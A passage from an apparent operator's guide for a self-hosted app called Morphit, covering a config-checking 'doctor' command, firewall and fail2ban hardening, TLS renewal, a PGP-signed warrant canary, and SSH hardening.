PGHOST=127.0.0.1     # postgres container's port-mapped address
PGPORT=5432
```

Add `~/.pgpass` to the morphit system user's home with the same password as `secrets/db_password`. The systemd timer + service files are unchanged — they just connect via TCP instead of UNIX socket.

### What to NOT use Docker for

- **The wizard.** `morphit-ops init` is meant to run as the host operator user, write to the repo, and print sudo commands. Running it inside a container is a footgun (paths and permissions don't match the host's).
- **One-shot CLI commands** (`morphit-ops register`, etc.). Same reason.

These should run on the host with the same Node version your image uses, against the running container's exposed ports.

### Troubleshooting: a service won't start (use `morphit-ops doctor`)

When the indexer or relay exits immediately on start with a
configuration error — `config validation failed: … Required`,
`[operator-config] … not in the operator allowlist`, an empty/missing
key file, or a key-file permission complaint — the fastest path is
the read-only preflight:

```
sudo morphit-ops doctor   # on the server, from any folder
```

What it does, and why it's trustworthy:

- For each service it reads exactly the settings files that
  service's systemd unit reads, in the unit's order and the unit's
  way (the last value wins): for the indexer `/opt/morphit/morphit.env`,
  `/opt/morphit/morphit.config.env` and `/etc/morphit/indexer.env`;
  for the relay the same two, then `/etc/morphit/relay.env`,
  `relay-vapid.env` and `relay-notify.env` (in `/etc/morphit`). The
  unit reads those files as the service's own user
  (`morphit-indexer`, `morphit-relay`), not as root, so doctor tries
  each file as that user (with `runuser`). A file that user cannot
  read, or a folder on the way that is closed to it, fails the check,
  as it stops the real start, and doctor prints the exact `sudo chown`
  / `sudo chmod` line that fixes it. A file the start-up helper fixes
  by itself at every start is not counted. Settings in your own shell
  are left out, as the unit starts without them. Run it with `sudo`:
  typed without it, it stops at once and says so. It then runs each service's **own** config loader via
  an internal `--check-config` mode that loads config and exits.
  Because it uses the services' real loaders and their real files, its
  verdict cannot drift from what the services actually require.
- It reports `✓ will start` / `✗ will NOT start` per service, and for
  a failure it surfaces the validation lines (not a stack trace) plus
  the fix.
- It **mutates nothing** — no files, no database, no started
  services. It does make a few READ-ONLY network calls (RPC
  reachability, and the federation batch-size probe below); `--no-rpc`
  skips all of them for a purely local check. The relay check runs
  *before* the passphrase-unlock step, so it never prompts; the
  security audit below reports whether the active key is plaintext or
  an encrypted envelope.
- Exit code: `0` if both services validate, `1` if either fails, `2`
  if Morphit's program files are not found in the install folder
  (`/opt/morphit`; it finds that by itself, whichever folder you run it
  from). `--json` emits a structured result for scripting.

This is the recommended first step before `systemctl start` on a
fresh install, and the first thing to reach for when a node that used
to boot suddenly won't after a config change. Note that `doctor`
validates *config*; it does not (and is not meant to) install or
start services or systemd units — that remains a manual/Ansible step.

`doctor` finishes with a read-only **security audit** (operator-only;
this is deliberately NOT exposed on the public `/v1/health` endpoint,
which would advertise a weak key to attackers). It reports:

- **Active-key encryption** — whether the relay key is an encrypted
  envelope (✓) or stored in **plaintext** (⚠, with the `morphit-ops
  edit-active-key` remediation). It detects this by reading only the
  first bytes of the key file to spot the envelope marker; it never
  prints key material. An encrypted key is unlocked at every start
  from the passphrase sealed with this host's systemd credential key
  (`/etc/morphit/relay_passphrase.cred`); nothing is typed.
- **Active-key file permissions** — whether anyone besides root and
  the relay's group can read the key file, by the rule the relay
  itself applies at start (owner-only, or `root:morphit-relay`
  `0640`/`0440`); anything looser is a warning with the exact fix.
- **Secret-file permissions** — `morphit.env` and
  `morphit.config.env` pass when only their owner can read them, or
  when they are `root:morphit` `0640`/`0440` (the shape the services'
  start-up helper gives them, so the services can read them through
  their group). Anything looser is a ⚠ that says who can read it and
  the exact command to fix it; `morphit.env` holds the database
  password, so this catches a real at-rest leak.
- **Federation batch size** (v1.18.0) — whether your reverse proxy
  will accept a BATCH of chat messages from a peer instance.

  Federated chat groups messages when a peer is already busy, because
  one connection over Tor or I2P completes one round trip at a time,
  and grouping is the only thing that makes a federation of any size
  affordable. A full group is a couple of hundred kilobytes; every
  other endpoint here takes a few. So a proxy configured for the rest
  of the API rejects the group before the indexer ever sees it.

  **That failure is invisible in every way that matters.** Nothing
  errors. Single messages keep working, so chat looks fine. It only
  bites when the instance is BUSY — which is when nobody is reading
  logs — and the symptom is "chat got slow again", which points at
  the network rather than at a proxy setting. If you UPGRADED to
  v1.18.0, your proxy config is by definition the old one, so this
  is the default state of an upgrade rather than an unlucky one.

  The check posts a deliberately oversized, deliberately invalid body
  to `/v1/federation/chat-fast` **through your public origin** and
  reports whether it got through. Two things about how it does that:

  - It goes through the public origin, never `127.0.0.1`. Probing
    loopback would skip the proxy entirely and report all-clear on
    exactly the box that has the problem.
  - The body is not a real transaction, so the indexer refuses it on
    its contents. That refusal is the PASS: it proves the bytes
    arrived, which is the only thing being tested. Nothing is
    delivered, nothing is stored, no signature is checked.

  On a privacy-only instance whose own `.onion` the host cannot
  resolve, it says it could not check and gives you the command to run
  by hand — it does not guess. The remediation, when it does fire, is
  a `/v1/federation` location with `client_max_body_size 256k;` (both
  `ops/nginx/web.conf` and `ops/nginx/indexer.conf` ship it) plus
  `MORPHIT_INDEXER_MAX_FEDERATION_BODY_BYTES` in your env, then a
  proxy reload.

Security findings are **advisory** — they do not change doctor's exit
code (which reflects boot-readiness), but a hardened instance should
show all green here. `--json` includes a `security` array.

### Troubleshooting: `morphit-ops` says "command not found"

**On a guided or Ansible install** the command is a shortcut at
`/usr/local/bin/morphit-ops` that always runs the copy in `/opt/morphit`.
Run it on the server, from any folder, as `sudo morphit-ops …` (the
instance's settings and keys are readable only by root). If the shortcut is
missing — the install did not finish — run what it runs:

```
cd /opt/morphit && sudo node apps/ops-cli/bin/morphit-ops.mjs <command>
```

(`sudo npm exec --offline --workspace apps/ops-cli morphit-ops -- <command>`
does the same.)

**On a hand-built checkout** (§49b, "Configure only") there is no shortcut
until the installer offers to create one. Run the tool from inside the Morphit repo
(its root), after `npm install` has populated `node_modules`, through
`npm exec --offline` — it resolves the tool only from the local workspace
and never contacts the npm registry:

```
cd ~/morphit                               # wherever the checkout is
npm install                                # (re)creates node_modules/.bin/morphit-ops
sudo npm exec --offline --workspace apps/ops-cli morphit-ops -- <command>
```

**Why never `npx morphit-ops`:** `morphit-ops` is a workspace-local tool,
not published on the public npm registry. Outside the repo (or before
`npm install`) `npx morphit-ops` falls through to the public registry, where
anyone could publish a package under that name, and `sudo npx` would run it as
root. A registry lookup is also a clearnet request, and it never runs Morphit. `npx --no-install` refuses to install it but still asks the registry
first (a clearnet request, even from a Tor-only box), so it is not the fix
either; `npm exec --offline --workspace apps/ops-cli` is. If a `git pull`
changed the workspace layout, re-run `npm install`.

Also possible, from the repo root:

```
cd apps/ops-cli && npm start -- init
```

Both run the local source without relying on the root `node_modules/.bin`
symlink. (`tsx`, which runs it, is a production dependency of
`apps/ops-cli`, so `npm install --omit=dev` keeps it.)

**Ansible operators:** the playbook (`ops/ansible/`) handles `npm install` for you on each run, and since an earlier release it verifies the `morphit-ops` bin is runnable as a post-install step — so a broken install fails the play with a clear error rather than surfacing later. If you re-deploy after a repo change, re-run the playbook; don't `git pull` on the target host out-of-band.

---

## 34. UFW firewall + fail2ban — extended hardening

The guided install (`RUN-A-MORPHIT-NODE.md` §6) sets up the basic UFW rules (allow 22, 80, 443; enable). This section is for operators who want to go further.

### Default-deny inbound, default-allow outbound

The default Ubuntu UFW config is already this. Verify:

```sh
sudo ufw status verbose
# Default: deny (incoming), allow (outgoing), disabled (routed)
```

If the inbound default is anything else, fix it:

```sh
sudo ufw default deny incoming
sudo ufw default allow outgoing
```

### SSH rate-limit instead of plain allow

Plain `ufw allow 22/tcp` lets an attacker hammer the SSH login forever. Better:

```sh
sudo ufw delete allow 22/tcp 2>/dev/null
sudo ufw limit 22/tcp comment 'SSH (rate-limited: 6 attempts in 30s)'
```

`limit` invokes the kernel's connection-tracking rate limiter — 6 connections in 30 seconds from any single IP, after which UFW drops the packets entirely (no TCP RST, no auth attempt).

### IPv6

Most VPS providers give you both v4 and v6. UFW manages both by default; verify:

```sh
grep IPV6 /etc/default/ufw
# Expected: IPV6=yes
```

If `no`, edit and `sudo ufw reload`.

### Postgres must NOT be exposed to the public internet

The indexer and relay connect to Postgres over `localhost:5432`.
**Postgres should never accept connections from anything else.**
Stock Ubuntu 24's `postgresql-contrib` package defaults to
`listen_addresses = 'localhost'`, which is correct.  But if
you've installed Postgres a different way — Docker, a custom
image, a PaaS that gives you a public-by-default cluster, or
a manually-edited `postgresql.conf` — verify before booting
the indexer:

```sh
sudo -u postgres psql -t -c "SHOW listen_addresses;"
# Expected: 'localhost' or '127.0.0.1'
# DANGER:   '*' or '0.0.0.0' (publicly reachable)
```

If it's wrong, fix it in `/etc/postgresql/*/main/postgresql.conf`
(the `*` glob picks the active major version — typically `17` on
Ubuntu 24, `16` on 22.04, etc.):

```
listen_addresses = 'localhost'
```

then `sudo systemctl restart postgresql`.

Also verify UFW (or whatever firewall you use) explicitly
denies inbound 5432:

```sh
sudo ufw status verbose | grep 5432
# Expected: nothing (UFW's default-deny policy already blocks it)
# DANGER:   "5432/tcp ALLOW Anywhere"
```

If a previous step accidentally exposed it:

```sh
sudo ufw delete allow 5432/tcp
sudo ufw deny 5432/tcp comment 'morphit DB — never public'
```

The same applies to Docker: `127.0.0.1:5432:5432` not
`5432:5432` — the latter binds to all interfaces (see §33
Docker compose example, which gets this right).

### fail2ban — second-layer SSH defense

UFW's rate limit catches the noisy attempts; fail2ban catches the patient ones (one attempt every 31 seconds). Default install on Ubuntu 24:

```sh
sudo apt install -y fail2ban
sudo systemctl enable --now fail2ban
```

The default `/etc/fail2ban/jail.d/defaults-debian.conf` only enables the `sshd` jail. Verify:

```sh
sudo fail2ban-client status
sudo fail2ban-client status sshd
```

A bantime of 10 minutes / 5 retries is the default. Increase for a public-facing operator instance:

```sh
sudo tee /etc/fail2ban/jail.d/morphit.local <<'EOF'
[sshd]
enabled = true
bantime = 1h
findtime = 10m
maxretry = 3
EOF
sudo systemctl restart fail2ban
```

### fail2ban for the relay — NOT VIABLE without breaking IP privacy

You might want to extend fail2ban to ban IPs that hammer
`/v1/account/create` after the per-IP spacing layer (§18 layer 3)
has already rejected them.  **This isn't possible with the relay's
default logging stance.**

The `access_log` middleware (`apps/relay/src/middleware/access_log.ts`)
is documented as an explicit no-IP-logging surface — see its
header comment, which references the relay's no-IP privacy
commitment in `docs/SECURITY.md`.  Without IP addresses in the relay's structured logs,
fail2ban has nothing to extract a `<HOST>` from.

This is a **deliberate, per-operator-choice tradeoff**:

- **Default (privacy-preserving):** the relay logs request method,
  path, status, duration, and rejection code (e.g.
  `code=spacing_cooldown`).  No IP.  fail2ban-for-relay is
  unavailable, but operators are not building a per-IP signup
  history that could be subpoenaed or leaked.
- **Custom build (operator opt-in):** if an operator chooses to
  log IPs for their instance — for example, on a dedicated
  high-volume frontend instance where banning persistent abusers
  is more important than IP privacy — they can fork
  `access_log.ts` to include `ip: clientIp` in the structured
  context.  The fail2ban filter regex would then need to match
  the actual structured log shape:

  ```
  failregex = ^.*\[access\] request .*ip=<HOST>.*code=spacing_cooldown.*$
  ```

  Note the module is `[access]` (not `[signup-spacing]`) and the
  code is `spacing_cooldown` (not `too_soon`).

**Recommended path for most operators:** rely on §18 layers 1-4
(global daily ceiling, per-IP daily cap, per-IP spacing, signed
invite tokens) to bound abuse — these all run inside the relay
and don't depend on log shape.  Save fail2ban for SSH and other
non-relay surfaces where IP-banning is unambiguously appropriate.

UFW's `limit` keyword (covered earlier in this section) gives
you SSH-style brute-force protection that doesn't need IP logs:
the kernel's connection-tracking rate-limiter drops packets at
the network layer when an IP exceeds the rate, with no
application visibility required.  Apply the same idea to port
443 if a particular IP is hammering the relay's HTTPS
endpoint.

### Lockout-prevention — don't lock yourself out

Before turning on aggressive `fail2ban` rules, make sure your own admin IP is exempt:

```sh
sudo fail2ban-client set sshd addignoreip <your.admin.ip>
# Persistent: edit /etc/fail2ban/jail.d/morphit.local and add:
# [DEFAULT]
# ignoreip = 127.0.0.1/8 ::1 <your.admin.ip>
```

---

## 35. TLS auto-renewal — quick reference

The full TLS section is in §14.5 above (Let's Encrypt + nginx). This is the operator-facing summary card.

### If you used Caddy

You don't need to do anything. Caddy renews automatically. Verify:

```sh
sudo journalctl -u caddy.service | grep -i 'certificate.*obtained\|renewed'
```

Should see entries every 60 days or so per domain.

### If you used nginx + certbot

Verify the timer is on:

```sh
systemctl list-timers | grep certbot
# Expected: certbot.timer  active  ...
```

If not, enable:

```sh
sudo systemctl enable --now certbot.timer
```

### If you used BunkerWeb

BunkerWeb's own Let's Encrypt client stays off (`AUTO_LETS_ENCRYPT=no`, §32): the host's certbot renews the certificate (its timer, above), and its deploy hook `/etc/letsencrypt/renewal-hooks/deploy/morphit-bunkerweb-reload.sh` (written by the Ansible `tls` role) makes the renewed files readable to BunkerWeb and reloads it. For a domain of its own the certificate also names `www.<domain>` (§32, "www.(your domain)").

**How Let's Encrypt's check reaches the server.** BunkerWeb answers every request for `/.well-known/acme-challenge/` itself, from its own folder inside its container (`/var/tmp/bunkerweb/lets-encrypt`), and never passes that path on to the web build behind it. So certbot uses its manual mode with two small hooks, `/usr/local/lib/morphit/certbot-bunkerweb-auth.sh` and `certbot-bunkerweb-cleanup.sh`: the first puts Let's Encrypt's file into that folder (`docker exec` into BunkerWeb), the second removes it. Nothing is stopped, not for the first certificate, not for `www`, not for any renewal. The install sets this up; `sudo morphit-ops upgrade` switches older settings (certbot's standalone mode, or the pause of BunkerWeb that upgrades up to v1.24.4 set for each renewal) once a test file in that folder comes back and a test renewal passes, and writes the hooks again if one is missing. A web-build (`webroot`) renewal cannot work behind BunkerWeb, and `sudo morphit-ops ssl` says so. Verify:

```sh
systemctl list-timers | grep certbot
ls /etc/letsencrypt/renewal-hooks/deploy/
grep -E '^(authenticator|manual_auth_hook|pre_hook)' /etc/letsencrypt/renewal/<your-domain>.conf   # expect: manual, the auth hook, no pre_hook
sudo certbot renew --dry-run
```

### Quarterly verification

Once a quarter, verify the cert chain on your live domain:

```sh
echo | openssl s_client -servername morphit.example.com -connect morphit.example.com:443 2>/dev/null \
  | openssl x509 -noout -dates -subject -issuer
```

Expected: `notAfter` is at least 30 days in the future. If less than 30 days and there's no recent renewal in your reverse-proxy logs, something's wrong with auto-renewal — investigate before it expires.

### What to do if auto-renewal breaks

Symptoms: cert expires, browsers show NET::ERR_CERT_DATE_INVALID, your monitoring (you DO have monitoring, right?) fires.

Manual renewal:

```sh
# Caddy:  systemctl reload caddy
# nginx + certbot:  certbot renew --force-renewal && systemctl reload nginx
# BunkerWeb:  sudo certbot renew --cert-name <your-domain> --force-renewal   (through BunkerWeb's own folder; the deploy hook reloads BunkerWeb)
```

Then investigate WHY auto-renewal broke. Most common causes:

1. **DNS A record changed** — the new IP doesn't match what the renewal HTTP-01 challenge expects.
2. **Port 80 firewalled** — HTTP-01 challenge requires inbound 80 from Let's Encrypt's network.
3. **certbot's deploy-hook missing** — cert was renewed but the proxy never reloaded. See §14.5 for the fix.
4. **Rate limit hit** — Let's Encrypt limits 50 certs/week/registered-domain. If you're testing renewal repeatedly, you can hit this.

## 36. Warrant canary — weekly automated regeneration

### What this is (plain language)

A **warrant canary** is a small signed text file your instance
publishes at `https://YOUR-DOMAIN/canary.txt`, re-published every
week. In it you state, in plain words, that nobody has secretly
forced you to spy on users or weaken Morphit (no NSL, no FISA
order, no gag order, no backdoor demand).

The trick: in many places the law can force you to spy AND forbid
you from saying so — but it generally cannot force you to keep
*actively lying* on a schedule. So if you are ever served such an
order, you simply **stop updating the canary**. After 14 days of
staleness, users (or a watchdog) who read the canary's `Generated:`
date treat it as silent and move to another instance. You never
have to say a word.

So your only ongoing job is boring: keep the file fresh — you
re-sign it about weekly **on your own machine and upload it to
the server.** DO NOT run this from a cron job on the server: a
seized box would keep auto-signing "all-clear" canaries forever,
silently turning your canary into a lie. Signing off-server is
what makes it a real dead-man's switch — it goes stale exactly
when it should (you're compelled and gagged, something happens to
you, or the box is seized without your key). The file is
**PGP-signed by your canary key** (which lives on your machine,
never on the server) and carries freshness proofs (the current
Blurt chain head, the current Bitcoin chain head, and a current
news headline) so readers can confirm it was generated recently
and not replayed from an old copy.

### Setup (done once — ON YOUR OWN MACHINE)

Do all of this on the machine you'll sign from (e.g. your laptop) —
the one place your canary PGP key lives. You only touch the server
in step 5, to upload the finished files.

1. **Make (or pick) a PGP signing key** on your machine. If you
   already have a release/canary key here, skip to step 2.

   ```sh
   gpg --quick-gen-key 'Morphit Operator <op@morphit.example>' \
       ed25519 sign 5y
   ```

   Note the **fingerprint** from the output — you will need it.

2. **Export your PGP public key** so users can verify signatures
   without contacting a key server (you upload it in step 5):

   ```sh
   FINGERPRINT="<from step 1>"
   gpg --armor --export "$FINGERPRINT" > /tmp/pgp_keys.asc
   ```

3. **Set the canary settings** in your shell (or a local file you
   `source`). All four are required:

   ```sh
   export MORPHIT_CANARY_PGP_KEY_ID="<your PGP fingerprint>"
   export MORPHIT_CANARY_OPERATOR_NAME="<display name, e.g. morphit.io>"
   export MORPHIT_CANARY_INSTANCE_ORIGIN="https://morphit.example.com"
   # Only shown in the canary text to identify which operator it is —
   # your relay account (MORPHIT_RELAY_ACCOUNT), e.g. morphit-relay.
   # No key is needed for it; the canary is signed only with PGP.
   export MORPHIT_CANARY_OPERATOR_ACCOUNT="<your relay account, e.g. morphit-relay>"

   # Optional — sensible defaults are used if you omit these:
   # The Blurt chain-head fetch fails over across the whole rotator
   # list (DEFAULT_BLURT_RPC_ENDPOINTS) by default, so a single dead
   # node won't stall the canary. Set this ONLY to pin one node on
   # purpose (leaving it unset is what you want):
   # export MORPHIT_CANARY_BLURT_RPC="https://rpc.blurt.one"
   # export MORPHIT_CANARY_NEWS_RSS="https://cointelegraph.com/rss"
   ```

   **No Blurt private key is involved** — the canary is signed only
   with your PGP key, which gpg manages. If you keep these in a
   file, `chmod 600` it and never commit it.

4. **Sign the canary** from your local repo checkout:

   ```sh
   cd ~/path/to/morphit          # your local checkout
   bash scripts/canary/generate.sh
   ```

   Success ends with `canary: wrote .../apps/web/static/canary.txt`
   — the freshly-signed file on YOUR machine. It is NOT live yet:
   nginx on the server serves from `build/`, not `static/`. Step 5
   puts it where it's served.

5. **Upload the signed files to the server's served dir**, then
   confirm the signature over the live URL:

   ```sh
   # copy up to a temp spot first (the served dir is root-owned),
   # then move both into place on the server:
   # scp -O: hardened servers turn SFTP off, which plain scp needs.
   scp -O apps/web/static/canary.txt /tmp/pgp_keys.asc you@your-server:/tmp/
   ssh you@your-server \
     'sudo cp /tmp/canary.txt /tmp/pgp_keys.asc /opt/morphit/apps/web/build/'

   # verify it's live + valid (your public key must be in your keyring):
   curl https://morphit.example.com/canary.txt | gpg --verify
   # Should report: Good signature from "Morphit Operator <op@...>"
   ```

   nginx serves the new files immediately — no restart needed.

6. **Keep it fresh — and mind two gotchas:**

   - **Re-sign + re-upload about weekly** (repeat steps 4–5); set a
     recurring reminder somewhere you'll see it. If you're ever
     compelled to spy on users, you simply stop — after 14 days a
     stale `Generated:` date is the signal users (or a watchdog) act
     on (there is no automatic banner; see the note below).
   - **After a `morphit-ops upgrade`.** An upgrade installs a fresh
     `build/`. It puts the canary served before it back, unchanged
     (`canary.txt` and `pgp_keys.asc`, the same signed bytes; their
     "Valid through" date still runs out on its own), so a canary
     signed on a **separate machine** (the recommended posture) stays
     up. If you sign on the **same box** you serve from, the upgrade
     also re-runs your refresh, which signs a new one. The upgrade asks
     you to re-run step 5 only when the canary it put back runs out
     within 5 days, or when it could not put the canary or its public
     key back, and says why (it copies only regular files with one
     name, never through a link inside the old install, holding a
     signed canary or public key blocks). (Upgrades run by v1.21.7 and earlier did not put
     it back: there, a canary signed elsewhere showed "missing" (red)
     in `morphit-ops health` until you re-ran step 5.) Either way the
     upgrade keeps `build/` and `static/` writable for your upload, and
     `scripts/canary/setup.sh` (remote mode) hands the served folder to
     your SSH login when it can — so you should not hit `Permission
     denied`.

   A freshness alarm for yourself (so you find out before your users
   do — catches an expired PGP key, a bad upload, a forgotten
   re-upload after a deploy). On the server, `morphit-ops health` also
   watches the served canary — red if it's missing or past its date,
   amber while it's still valid but low on remaining time (the sign a
   weekly refresh has stalled). For an independent check from OUTSIDE
   the server, run the verifier from your OWN machine; it checks
   the live URL exactly as a user's browser would:

   ```sh
   # daily cron on YOUR machine (not the server):
   cd ~/path/to/morphit
   if ! ./node_modules/.bin/tsx scripts/canary/verify.ts \
          https://morphit.example.com/canary.txt \
          --fingerprint <your-canary-key-40-hex-fingerprint>; then
       echo "Morphit canary stale or invalid" \
         | mail -s "morphit canary FAILED" you@example.com
   fi
   ```

   The verifier checks the PGP signature itself, against the key
   whose fingerprint you pass (add `--key-file pgp_keys.asc` if that
   key is not in your keyring). Learn that fingerprint out of band —
   never from the server that serves the canary. Exit codes: `0`
   good signature by THAT key and fresh; `1` anything else (no `gpg`,
   no key, a forged or unsigned canary, another key, stale); `2`
   valid with warnings; `3` with `--structure-only` (a template or
   draft check: nothing is verified).

   (The Security page already explains the 14-day rule to users and
   links to your `/canary.txt` — nothing to set up there. Note there
   is no *automatic* staleness banner: detecting a stopped canary is
   the user's / a watchdog's job, done by reading the `Generated:`
   date. That manual check IS the canary's whole point.)

### What to do if you are served with a gag order

This is the canary's whole point. **Do not lie.** Stop updating
the canary. Your users switch to other operators (the
federation), and Morphit's marketplace continues without you.
That is by design. If you cannot even tell anyone you have
stopped, just stop re-signing and re-uploading it — the
`Generated:` date stops advancing, and users (or a watchdog)
who read it treat a canary that hasn't updated in 14 days as
silent and switch — the Security page states exactly that rule.

### Privacy considerations

The generator fetches three external resources when you run it
(on your signing machine, never on user devices):

- a Blurt RPC for the chain head (defaults to the built-in
  `DEFAULT_BLURT_RPC_ENDPOINTS` rotator with failover — any Blurt
  RPC works; pin one with `MORPHIT_CANARY_BLURT_RPC` if you prefer);
  if every one fails, the hidden RPC nodes
  (`DEFAULT_HIDDEN_BLURT_RPC_ENDPOINTS`) are asked all at once through
  the box's Tor proxy or i2pd and the fastest valid answer is used —
  never directly (v1.21.15),
- a Bitcoin chain head from five public providers in turn
  (Blockstream, mempool.space, Blockchain.com, Blockchair,
  BlockCypher; `scripts/canary/btcHeadFailover.ts`); if every one
  fails, the onion and I2P Esplora explorers the fee verifier uses
  (`DEFAULT_CANARY_BTC_HIDDEN_SOURCES`) are asked all at once through
  the box's Tor proxy (`MORPHIT_CANARY_TOR_SOCKS`, default
  `127.0.0.1:9050`; an `.i2p` one through `MORPHIT_CANARY_I2P_HTTP_PROXY`,
  default `127.0.0.1:4444`) and the first head two of them agree on is
  used — never directly (v1.21.15). Pinning `MORPHIT_CANARY_BTC_EXPLORER`
  asks that one only,
- an RSS feed for news entropy (default Cointelegraph — choose any
  high-frequency public feed you trust), then five other newsrooms' feeds;
  if none gives a headline, onion news feeds (by default the BBC's;
  `MORPHIT_CANARY_ONION_NEWS_RSS`, space-separated `.onion` URLs, replaces the
  list) are asked all at once through the box's Tor proxy and the fastest
  headline is used — never directly (v1.21.15). They get 60 seconds
  (`MORPHIT_CANARY_ONION_NEWS_WAIT`, 1-600); then every fetch still running is
  stopped.

On a Tor-only box (an `.onion` or `.b32.i2p` origin, or
`MORPHIT_CANARY_TOR_ONLY=1`) all three go through the box's Tor SOCKS
proxy, never directly: the chain head from the hidden Blurt RPC nodes
(your pinned ones first, then the others; each group all at once, the fastest
valid answer wins; v1.21.15),
the Bitcoin head first from the onion and I2P explorers (all at once, the first
head two of them agree on wins; v1.21.15), then from the usual `https://` addresses
through a Tor exit, with the certificate checked as for a direct
connection; the news headline first from the onion feeds (all at once, the
fastest wins; v1.21.15), then the clearnet feeds through a Tor exit. (Before this was fixed, every Bitcoin explorer failed over Tor
and a Tor-only canary's Bitcoin block height read "(unavailable at signing time …)".)

What these sources answer goes into a signed statement, so it is checked
first (v1.21.15): a Blurt head must be a real block id that carries its height,
a Bitcoin hash must show its proof of work, every answer is read up to 64 KB,
and the headline is cut to one line of plain ASCII (at most 200 characters;
one holding `-----` is not used) and filled in literally.

Users who fetch /canary.txt only hit your own static file, so the
canary never leaks user IPs to third parties.

**Which code the weekly refresh runs.** On a same-box canary the refresh
script (`~/.morphit/update-canary.sh`) runs the canary code of the tree
named in its `REPO=` line. `scripts/canary/setup.sh` records the deployed
install (`/opt/morphit`) when the served `build/` belongs to it, so every
upgrade brings new canary code with it; older setups recorded the folder
setup ran from (an unpacked `~/Downloads/morphit`), which no upgrade
updates. `morphit-ops upgrade` repairs the refresh the system timer runs
as root: it points `REPO=` at the install, and an old-form script (one
that took the public key from that folder) is rewritten in the current
form with the same key, operator, origin and account, the public key
exported once from root's keyring into `/root/.morphit/canary`. A refresh
script in another account's home is not changed by root; the upgrade
names the command to run as that account.

## 37. Comprehensive server hardening — defense-in-depth checklist

The earlier sections (§5 in `RUN-A-MORPHIT-NODE.md`, §32 BunkerWeb,
§34 UFW + fail2ban, §35 TLS) cover the application-layer defenses.
This section covers everything else — the OS / kernel / SSH /
database / process-isolation / monitoring / physical layers an
attacker will probe once they realize the application itself
isn't trivially exploitable.

**The threat model for this section** is a determined attacker
who has already seen the public source code and exhausted the
obvious application-layer attacks documented in `SECURITY.md`.
What's left is host-level intrusion: SSH brute-force, kernel
exploits, lateral movement from a low-priv compromise, log
tampering, backup theft, evil-maid attacks on a stolen disk.
Each subsection here is a concrete, copy-pasteable defense.

**This section is a *checklist*, not a step-by-step.**  Treat
each subsection as independent and skippable — every one of
them improves the security posture, and skipping any one of
them is a tradeoff you should make consciously, not by
default.  An operator who applies all of them is well above
the typical-VPS-deployment baseline.

### Before you start — the three highest-stakes gotchas

If you only remember three things from this section, remember
these.  Each one is a footgun that costs more than the time
spent reading it.

1. **SSH lockout (§37.1).**  Before reloading sshd after the
   key-only / no-root config change, open a SECOND ssh session
   to the host and confirm key-based login works in it.  Only
   then close the first session.  Every doc says this; people
   still get it wrong; the recovery path is console / KVM
   access to the VPS.

2. **BunkerWeb trusted-proxy IPs (§32).**  The relay trusts
   forwarded headers by default from loopback plus
   `172.16.0.0/12` (Docker's default bridge pool, which covers
   the shipped compose). It can go wrong in two opposite ways:
   - If your frontend container is OUTSIDE that range and you do
     NOT set `MORPHIT_RELAY_TRUSTED_PROXY_IPS`, the relay sees
     every user as the same address (the container's).  One
     abuser exhausts the daily rate limit for everyone.
   - If you set it too WIDE (e.g., `0.0.0.0/0`), anyone can
     spoof `X-Forwarded-For` and bypass rate limiting entirely.

   Set it to the exact CIDR/IP of your BunkerWeb upstream.  See
   §32 for the Docker-compose bridge case.

3. **Postgres binding (§37.8).**  If `postgresql.conf` has
   anything other than `localhost` / `127.0.0.1` in
   `listen_addresses`, you're exposed to the network.  Default
   is loopback-only; verify it wasn't changed by Docker or by
   a well-meaning previous admin.  Test from an external IP:
   `psql -h <public-ip> -U morphit_indexer` should time out,
   never connect.

### Suggested apply order

Subsections are independent and can be applied in any order,
but a sensible sequence for a fresh deployment is:

  §37.1 → §37.2 → §37.3 → §37.4 → §37.5 → §37.6 → §37.7
  → §37.8 → §37.9 → §37.10 → §37.11 → §37.12 → §37.13
  → §37.14 → §37.15 → §37.16 → §37.17 → §34 (UFW + fail2ban)
  → §35 (TLS) → §32 (BunkerWeb) → §38 (squatter defense)
  → §37.18 (verification map)

Test after each.  If you're triaging a partially-hardened
existing deployment, start with §37.18 to identify what's
missing and work backwards.

### 37.1 SSH hardening

Default Ubuntu sshd_config is OK but not great.  Tighten it.
Edit `/etc/ssh/sshd_config.d/99-morphit-hardening.conf` (a
new file in the `.d` directory wins over the main config):

```
# Refuse password authentication entirely.  Keys only.
# DANGER: lock yourself in via a working key BEFORE setting
# this!  Test from a SECOND ssh session that key login works,
# THEN apply this and reload sshd.
PasswordAuthentication no
ChallengeResponseAuthentication no
KbdInteractiveAuthentication no
UsePAM yes

# Refuse root login.  Use a sudo-capable operator account.
PermitRootLogin no

# Lower the brute-force surface.  Default is 6.
MaxAuthTries 3
MaxSessions 5

# Disconnect idle sessions after 10 minutes.
ClientAliveInterval 300
ClientAliveCountMax 2

# Whitelist by user.  Replace 'morphit' with whatever account
# you use to operate the host.
AllowUsers morphit
# (optional) AllowGroups sudoers

# Refuse X11 / agent / TCP forwarding unless you actually use
# them.  If you do, comment these out.
AllowTcpForwarding no
X11Forwarding no
AllowAgentForwarding no
PermitTunnel no

# Slow-loris defense — don't let half-open SSH connections
# linger.
LoginGraceTime 30s

# Modern crypto only — no RSA-1024 leftovers, no DSA, no MD5
# HMACs.  Ubuntu 24's defaults are already mostly fine; this
# is belt-and-suspenders.
HostKeyAlgorithms ssh-ed25519,rsa-sha2-512,rsa-sha2-256
KexAlgorithms curve25519-sha256,curve25519-sha256@libssh.org,diffie-hellman-group16-sha512
Ciphers chacha20-poly1305@openssh.com,aes256-gcm@openssh.com,aes128-gcm@openssh.com
MACs hmac-sha2-512-etm@openssh.com,hmac-sha2-256-etm@openssh.com,umac-128-etm@openssh.com

# Log every login (success/fail) to syslog, which auditd then
# captures (see §37.6).
LogLevel VERBOSE
```

Apply:

```sh
# CRITICAL: open a SECOND ssh session and confirm key-only
# login works in it BEFORE reloading sshd.  If you can't log
# in to the second session, fix sshd_config in the FIRST
# session (which is still alive) before reloading.
sudo sshd -t  # syntax check; must print nothing on success
sudo systemctl reload ssh
```

**Optional: change the SSH port.**  Moves you off the bot
firehose (port 22 is scanned constantly).  Doesn't add real
security against a targeted attacker, but reduces log noise
by 99%+.  If you do this, update UFW (`sudo ufw allow 2222/tcp`
or whatever you pick) BEFORE reloading sshd.

### 37.2 Unattended security upgrades

Since v1.24.7 the server keeps itself patched, and every
`morphit-ops upgrade` (and a fresh install, last) checks that it does.
You hear about it only when it stops working. What it sets up, from
`/etc/morphit/updates.env` (written with these defaults when missing):

```sh
MORPHIT_SECURITY_UPDATES=on        # Ubuntu's security fixes, every day
MORPHIT_AUTO_RESTART=on            # restart when a fix needs it ...
